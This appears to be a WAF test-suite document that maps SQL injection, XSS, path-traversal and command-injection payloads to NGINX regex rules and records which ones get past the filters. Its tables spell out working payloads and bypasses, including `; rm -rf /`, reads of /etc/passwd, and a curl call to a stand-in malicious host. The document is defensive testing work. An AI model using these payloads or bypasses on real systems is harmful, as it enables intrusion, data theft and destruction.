# Payload Taxonomy

**Purpose:** Classify every attack payload in `attack-scripts/attack_generator.py` by OWASP category, CWE, evasion technique, and the specific NGINX regex pattern in `nginx/conf/nginx.conf` that is *intended* to catch it. The goal is to expose the **adversarial intent** behind each test datum — not just *what* was fired, but *why it matters* and *which defensive rule is on the hook*.

This is the artifact a security-focused reviewer reads to confirm the tester understands the attack surface, not just the test runner.

## Reading guide

- **Technique:** the evasion category — e.g., raw injection, URL-encoded, case-variant, comment-fragmented, nested-quote, separator-chaining.
- **Targets rule:** the line range in `nginx/conf/nginx.conf` whose regex this payload is designed to test (positive coverage) — or, if the rule has a gap, *fails to test* (negative coverage).
- **WAF behavior:** Blocked / Allowed (per the measured run); aligns with the test case in [`test-cases.md`](test-cases.md).

---

## A. SQL injection — `attack_generator.py:43-54` → `/search?q=`

| # | Payload | Technique | OWASP / CWE | Targets rule | WAF behavior | Linked TC |
|---|---|---|---|---|---|---|
| 1 | `' OR '1'='1` | Boolean tautology, OR conjunction | A03 / CWE-89 | `nginx.conf:30` (`'.*or.*'.*=`) | Blocked | TC-005 |
| 2 | `' OR 1=1--` | Tautology + comment | A03 / CWE-89 | `:30`, `:32` (`--`) | Blocked | TC-005 |
| 3 | `admin'--` | Auth-bypass via comment | A03 / CWE-89 | `:32` | Blocked | TC-007 |
| 4 | `' UNION SELECT NULL--` | Column-count probe via UNION | A03 / CWE-89 | `:24` (`union.*select`), `:32` | Blocked | TC-006 |
| 5 | `' UNION SELECT username, password FROM users--` | Data-exfiltration UNION | A03 / CWE-89 | `:24`, `:25` (`select.*from`), `:32` | Blocked | TC-006 |
| 6 | `1' ORDER BY 1--` | Column enumeration via ORDER BY | A03 / CWE-89 | `:32` (comment marker only) | Blocked | TC-007 |
| 7 | `' AND 1=0 UNION ALL SELECT NULL, NULL--` | UNION-based exfil with AND | A03 / CWE-89 | `:24`, `:25`, `:32` | Blocked | TC-006 |
| 8 | `'; DROP TABLE users--` | Destructive stacked query | A03 / CWE-89 | `:28` (`drop.*table`), `:32` | Blocked | TC-008 |
| 9 | `' OR 'x'='x` | Tautology variant | A03 / CWE-89 | `:30` | Blocked | TC-005 |
| 10 | `1' AND '1'='1` | **AND-only tautology — bypass** | A03 / CWE-89 | *No matching rule.* `:30` only matches `OR`. | **Allowed** | TC-009 → **BUG-001** |

## B. Cross-site scripting — `attack_generator.py:71-82` → `/reflect?input=`

| # | Payload | Technique | OWASP / CWE | Targets rule | WAF behavior | Linked TC |
|---|---|---|---|---|---|---|
| 1 | `<script>alert('XSS')</script>` | Classic tag + alert | A03 / CWE-79 | `:39` (`<script`), `:44` (`alert(`) | Blocked | TC-010 |
| 2 | `<img src=x onerror=alert('XSS')>` | Event-handler on broken tag | A03 / CWE-79 | `:41` (`onerror=`), `:44` | Blocked | TC-011 |
| 3 | `<svg/onload=alert('XSS')>` | SVG self-closing onload | A03 / CWE-79 | `:42` (`onload=`), `:44` | Blocked | TC-013 |
| 4 | `javascript:alert('XSS')` | Pseudo-protocol URI | A03 / CWE-79 | `:40` (`javascript:`), `:44` | Blocked | TC-012 |
| 5 | `<iframe src='javascript:alert("XSS")'></iframe>` | Iframe + JS URI | A03 / CWE-79 | `:43` (`<iframe`), `:40`, `:44` | Blocked | TC-013 |
| 6 | `<body onload=alert('XSS')>` | Body-tag handler | A03 / CWE-79 | `:42`, `:44` | Blocked | TC-011 |
| 7 | `<input onfocus=alert('XSS') autofocus>` | Autofocus-triggered handler | A03 / CWE-79 | `:44` (only) | Blocked | TC-011 |
| 8 | `<select onfocus=alert('XSS') autofocus>` | Variant of #7 | A03 / CWE-79 | `:44` | Blocked | TC-011 |
| 9 | `<textarea onfocus=alert('XSS') autofocus>` | Variant of #7 | A03 / CWE-79 | `:44` | Blocked | TC-011 |
| 10 | `<img src=x:alert(alt) onerror=eval(src) alt=xss>` | eval-chained handler | A03 / CWE-79 | `:41`, `:45` (`eval(`) | Blocked | TC-011 |

**Coverage observation:** rule `:44` (`alert\(`) acts as the catch-all and would not survive a payload that uses `prompt()` or `confirm()` instead — a deliberately curated test corpus that happens to all contain `alert(`. Recommended exploratory case for next cycle: `<img src=x onerror=prompt(1)>`.

## C. Path traversal — `attack_generator.py:100-107` → `/file?path=`

| # | Payload | Technique | OWASP / CWE | Targets rule | WAF behavior | Linked TC |
|---|---|---|---|---|---|---|
| 1 | `../../etc/passwd` | Raw double-dot | A01 / CWE-22 | `:51` (`\.\.`), `:53` (`/etc/passwd`) | Blocked | TC-014 |
| 2 | `../../../etc/passwd` | Depth-3 raw | A01 / CWE-22 | `:51`, `:53` | Blocked | TC-014 |
| 3 | `....//....//etc/passwd` | Double-dot doubling (NGINX normalization bypass attempt) | A01 / CWE-22 | `:51`, `:53` | Blocked | TC-014 |
| 4 | `..%2F..%2Fetc%2Fpasswd` | URL-encoded slash | A01 / CWE-22 | `:51`, `:53` (after `$args` decode) | Blocked | TC-015 |
| 5 | `/etc/passwd` | Absolute path (no traversal needed) | A01 / CWE-22 | `:53` | Blocked | TC-016 |
| 6 | `../../proc/self/environ` | Linux process-self enumeration | A01 / CWE-22 | `:51`, `:54` (`/proc/self`) | Blocked | TC-014 |
| 7 | `../../../var/log/nginx/access.log` | Self-targeting log read | A01 / CWE-22 | `:51` (no `/var/log` rule) | Blocked | TC-014 |
| 8 | `....\\....\\windows\\system32\\config\\sam` | Windows-path traversal | A01 / CWE-22 | `:51` (double-dots present) | Blocked | TC-015 |

**Coverage observation:** the path-traversal map is the simplest of the four (4 patterns) but achieves 100% coverage of the test corpus because `\.\.` catches every variant of `..` regardless of encoding. A `%2e%2e` payload that *avoids* literal dots would not hit `:51` directly; rule `:52` (`%2e%2e`) is the safety net.

## D. Command injection — `attack_generator.py:125-134` → `/ping?host=`

| # | Payload | Technique | OWASP / CWE | Targets rule | WAF behavior | Linked TC |
|---|---|---|---|---|---|---|
| 1 | `127.0.0.1; cat /etc/passwd` | Semicolon + allowlisted binary | A03 / CWE-78 | `:60` (`;\s*(cat\|ls\|rm\|wget\|curl)`) | Blocked | TC-017 |
| 2 | `127.0.0.1 && cat /etc/passwd` | **AND-conjunction — bypass** | A03 / CWE-78 | *No matching rule* | **Allowed** | TC-023 → BUG-004 (variant) |
| 3 | `127.0.0.1 \| cat /etc/passwd` | Pipe + allowlisted binary | A03 / CWE-78 | `:61` (`\|.*cat`) | Blocked | TC-018 |
| 4 | `127.0.0.1; ls -la` | **Semicolon + ls with flag — bypass** | A03 / CWE-78 | *Should match `:60` but does not in practice* | **Allowed** | TC-021 → BUG-002 |
| 5 | `` localhost`cat /etc/passwd` `` | Backtick command substitution | A03 / CWE-78 | `:62` (`` `.*` ``) | Blocked | TC-019 |
| 6 | `$(cat /etc/passwd)` | Subshell command substitution | A03 / CWE-78 | `:63` (`\$\(.*\)`) | Blocked | TC-020 |
| 7 | `127.0.0.1; whoami` | **Semicolon + non-allowlisted binary — bypass** | A03 / CWE-78 | *No matching rule* (`whoami` ∉ allowlist) | **Allowed** | TC-022 → BUG-003 |
| 8 | `; rm -rf /` | Destructive + allowlisted binary | A03 / CWE-78 | `:60` (`rm`) | Blocked | TC-018 |
| 9 | `localhost && curl http://malicious.com` | **AND-chained SSRF — bypass** | A03+A10 / CWE-78+CWE-918 | *No matching rule* (`&&` not recognized) | **Allowed** | TC-023 → BUG-004 |

**Coverage observation:** the cmd-injection map fails on 3 of 9 payloads and the failures are not random — they share two root causes (no `&&`/`||` chaining; closed binary allowlist). All three are addressable with the single structural pattern proposed in BUG-004's *Suggested fix*: `[;&|]{1,2}\s*\S+`.

## E. Rate-limit probe — `attack_generator.py:146-160`

20 sequential GETs to `/search?q=testN` at 100 ms spacing. Not a payload class per se — verifies the rate-limit boundary (REQ-007, REQ-008 via TC-024, TC-025). Tested separately from the four signature maps because it exercises NGINX's `limit_req_zone`, not its `map`-based filtering.

## F. Legitimate traffic — `attack_generator.py:168-173`

4 control payloads ensuring positive cases (the WAF does not over-block). Mapped to TC-001 through TC-004.

---

## Closing observation

The corpus is well-balanced for the four signature maps as written — each rule has multiple matched payloads — but the 4 documented bypasses cluster in two attack classes (SQLi: 1; cmd injection: 3), confirming the README's framing that those two maps are the weakest. A next-cycle exploratory pass should focus on:

1. Case-variant SQL keywords (`UnIoN`, `SeLeCt`) — the `~*` map prefix is case-insensitive, so this *should* be safe, but worth verifying.
2. Comment-fragmented SQL (`UN/**/ION SE/**/LECT`) — would defeat the literal `union.*select` regex if NGINX `$args` does not normalize.
3. Polyglot XSS that omits `alert(`, `eval(`, and any event handler in the allowlist.
4. UTF-8/URL-encoding combinations of `..` for path traversal.
